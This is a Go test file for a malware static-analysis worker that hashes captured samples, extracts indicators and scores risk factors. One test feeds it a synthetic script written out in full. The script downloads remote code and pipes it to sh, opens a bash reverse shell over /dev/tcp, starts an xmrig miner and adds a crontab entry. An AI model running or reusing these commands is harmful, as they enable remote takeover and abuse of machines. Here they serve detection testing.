package analysis

import (
	"crypto/sha1"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"math/rand/v2"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode"
	"unicode/utf8"

	"github.com/harperaa/gideon/v3/internal/artifacts"
	"github.com/harperaa/gideon/v3/internal/staticreport"
	"github.com/harperaa/gideon/v3/internal/tracer"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

type discardTracer struct{}

func (discardTracer) TraceEvent(tracer.Event) {}

func staticOf(t *testing.T, data []byte, change func(*Report)) *staticreport.Report {
	t.Helper()
	report := &Report{Size: int64(len(data)), BytesAnalyzed: int64(len(data))}
	if change != nil {
		change(report)
	}
	analyze(t.Context(), data, builtinRules(t), report)
	require.NotNil(t, report.Static)
	return report.Static
}

func factors(static *staticreport.Report) map[string]int {
	out := make(map[string]int)
	for _, factor := range static.RiskFactors {
		out[factor.Factor] = factor.Points
	}
	return out
}

// Whatever way a file reached the quarantine, it gets a complete report.
func TestWorker_AnalyzesEverySource(t *testing.T) {
	f := newFixture(t)
	capturer, err := artifacts.New(artifacts.Config{
		Directory: f.config.Quarantine, MinBodyBytes: 1, MaxArtifactBytes: 1 << 20, MaxTotalBytes: 64 << 20,
		RateLimitRequests: 100, RateLimitWindowSeconds: 60, QueueSize: 16,
	}, discardTracer{})
	require.NoError(t, err)
	defer capturer.Close(10 * time.Second)

	stored := make(map[string]string)
	contents := make(map[string]string)
	for _, source := range []string{
		artifacts.SourceHTTPBody, artifacts.SourceHTTPUpload, artifacts.SourceInlinePayload, artifacts.SourceSCPUpload,
		artifacts.SourceFTPUpload, artifacts.SourceOperatorUpload, artifacts.SourceDetonationDrop,
	} {
		content := "#!/bin/sh\n# synthetic " + source + "\necho http://a.example/" + source + "\n"
		result, err := capturer.Store(t.Context(), artifacts.Sample{
			Origin: artifacts.Origin{Protocol: "TEST", SourceIP: "192.0.2.10"}, Source: source, Data: []byte(content),
		})
		require.NoError(t, err)
		require.True(t, result.Stored)
		stored[source], contents[source] = result.SHA256, content
	}
	assert.Equal(t, len(stored), f.run(t))

	reports := f.reports(t)
	for source, name := range stored {
		report, err := reports.Read(name)
		require.NoError(t, err, source)
		assert.Equal(t, source, report.Source)
		static := report.Static
		require.NotNil(t, static, source)
		sum := sha1.Sum([]byte(contents[source]))
		assert.Equal(t, hex.EncodeToString(sum[:]), static.SHA1)
		assert.Equal(t, name, static.SHA256)
		assert.Len(t, static.MD5, 32)
		assert.Equal(t, int64(len(contents[source])), static.Size)
		assert.NotEmpty(t, static.MimeType)
		assert.NotEmpty(t, static.FileType)
		assert.Positive(t, static.Entropy)
		assert.Len(t, static.IOCs.URLs, 1)
		assert.False(t, static.Truncated)
		assert.Equal(t, AnalyzerVersion, static.AnalyzerVersion)
		assert.False(t, static.AnalyzedAt.IsZero())
	}
}

// A capture that hit the size limit has headers that point outside the file.
func TestWorker_AnalyzesTruncatedArtifacts(t *testing.T) {
	f := newFixture(t)
	complete, _ := syntheticELF(t, "")
	content := string(complete[:len(complete)-200])
	name := f.addValid(t, content) // its metadata says "truncated"
	assert.Equal(t, 1, f.run(t))

	report, err := f.reports(t).Read(name)
	require.NoError(t, err)
	assert.Equal(t, "elf", report.FileType.Type)
	static := report.Static
	require.NotNil(t, static)
	assert.True(t, static.Truncated)
	assert.Equal(t, name, static.SHA256, "the hash covers the captured part")
	assert.Contains(t, static.RiskReasons, fmt.Sprintf("partial file: captured %d of unknown bytes (+5)", len(content)))
	assert.Equal(t, pointsPartialFile, factors(static)["partial_file"])
	assert.Contains(t, factors(static), "executable")
}

func TestStatic_Factors(t *testing.T) {
	encoded := base64.StdEncoding.EncodeToString([]byte("synthetic text that is long enough to decode"))
	for name, tc := range map[string]struct {
		data string
		want map[string]int
	}{
		"nothing": {"a harmless note\n", map[string]int{}},
		"url":     {"see http://a.example/x\n", map[string]int{"url": pointsURL}},
		"ip":      {"host 198.51.100.7 is up\n", map[string]int{"ip": pointsIP}},
		"one command keyword is common": {"please use curl for this\n", map[string]int{}},
		"command keywords":              {"please use curl or wget for this\n", map[string]int{"keywords_command": pointsCommandKeywords}},
		"part of a word":                {"curlywurly wgetter ransomed\n", map[string]int{}},
		"mining":                        {"a note about cryptonight\n", map[string]int{"keywords_mining": pointsMiningKeywords}},
		"ransomware":                    {"Your FILES have been encrypted\n", nil},
		"ransom note":                   {"All your files are encrypted\n", map[string]int{"keywords_ransomware": pointsRansomwareKeywords}},
		"c2":                            {"a note about meterpreter\n", map[string]int{"keywords_c2": pointsC2Keywords}},
		"encoded":                       {"value " + encoded + "\n", map[string]int{"encoded_content": pointsEncodedContent}},
		"script":                        {"#!/bin/sh\ntrue\n", map[string]int{"script": pointsScript}},
		"script in an image":            {"GIF89a<?php echo 1; ?>", map[string]int{"script_in_image": pointsScriptInImage}},
	} {
		t.Run(name, func(t *testing.T) {
			static := staticOf(t, []byte(tc.data), nil)
			if tc.want == nil {
				assert.Contains(t, factors(static), "keywords_ransomware", "case does not matter")
				return
			}
			assert.Equal(t, tc.want, factors(static))
			sum := 0
			for _, factor := range static.RiskFactors {
				sum += factor.Points
			}
			assert.Equal(t, sum, static.RiskScore)
			assert.Len(t, static.RiskReasons, len(static.RiskFactors))
		})
	}

	t.Run("packed executable", func(t *testing.T) {
		data, _ := syntheticELF(t, "")
		random := rand.New(rand.NewPCG(1, 2))
		for range 32 << 10 {
			data = append(data, byte(random.Uint32()))
		}
		got := factors(staticOf(t, data, nil))
		assert.Equal(t, pointsExecutable, got["executable"])
		assert.Equal(t, pointsHighEntropy, got["high_entropy"])
	})
	t.Run("rules", func(t *testing.T) {
		report := &Report{Rules: []RuleMatch{
			{Name: "a", Severity: "high"}, {Name: "a", Severity: "high", Layer: 1}, {Name: "b", Severity: "medium"}, {Name: "c", Severity: "?"},
		}}
		static := newStatic(report, newCollector())
		assert.Equal(t, map[string]int{"rule:a": 30, "rule:b": 15, "rule:c": 5}, factors(static))
		assert.Equal(t, 50, static.RiskScore, "a rule counts once")
		assert.Contains(t, static.RiskReasons, "matches rule a, severity high (+30)")
	})
	t.Run("only part was read", func(t *testing.T) {
		static := staticOf(t, []byte("a harmless note\n"), func(r *Report) { r.Size = 1000 })
		assert.Zero(t, static.RiskScore)
		assert.Contains(t, static.RiskReasons, "analysis covers the first 16 of 1000 bytes (+0)")
	})
}

func TestStatic_ScoreIsDeterministicAndCapped(t *testing.T) {
	data := []byte("#!/bin/sh\nwget http://198.51.100.9/a.sh -O a; chmod +x a; curl http://198.51.100.9/b | sh\n" +
		"bash -i >& /dev/tcp/198.51.100.8/4444 0>&1\nxmrig -o stratum+tcp://pool.example:3333\n" +
		"your files are encrypted\necho '* * * * * x' | crontab -\n")
	first := staticOf(t, data, nil)
	assert.Equal(t, staticreport.MaxRiskScore, first.RiskScore)
	for range 5 {
		assert.Equal(t, first, staticOf(t, data, nil))
	}
	assert.Contains(t, first.IOCs.Keywords, "command:wget")
	assert.Contains(t, first.IOCs.Keywords, "mining:xmrig")
	assert.Contains(t, first.IOCs.Keywords, "c2:/dev/tcp/")
}

func TestStatic_LimitsAndDuplicates(t *testing.T) {
	var data strings.Builder
	for i := range 1000 {
		fmt.Fprintf(&data, "\x00http://host-%d.example/%s\x00admin-%d@mail.example\x00http://same.example/x\x00", i, strings.Repeat("x", 400), i)
	}
	static := staticOf(t, []byte(data.String()), nil)
	assert.Len(t, static.Strings, staticreport.MaxStrings)
	assert.Greater(t, static.StringsTotal, staticreport.MaxStrings)
	for _, s := range static.Strings {
		assert.LessOrEqual(t, utf8.RuneCountInString(s), staticreport.MaxStringChars)
	}
	for _, list := range [][]string{static.IOCs.URLs, static.IOCs.Domains, static.IOCs.Emails} {
		assert.LessOrEqual(t, len(list), staticreport.MaxIOCs)
		sorted := slices.Clone(list)
		slices.Sort(sorted)
		assert.Len(t, slices.Compact(sorted), len(list), "no duplicates")
	}
	assert.Len(t, static.IOCs.URLs, staticreport.MaxIOCs)
	assert.NotContains(t, strings.Join(static.IOCs.URLs, " "), "http://", "defanged")
}

func TestStatic_BadBytes(t *testing.T) {
	data := []byte("#!/bin/sh\n\x1b[31mred\x1b[0m \xff\xfe http://a.example/\x1b]0;t\x07 \xc3\x28 \u202eevil \x00\x01 some more text\n")
	static := staticOf(t, data, nil)
	texts := slices.Concat(static.Strings, static.IOCs.URLs, static.IOCs.Domains, static.IOCs.Keywords, static.RiskReasons, []string{static.FileType})
	for _, text := range texts {
		assert.True(t, utf8.ValidString(text), "%q", text)
		assert.False(t, strings.ContainsFunc(text, unicode.IsControl), "%q", text)
	}
}
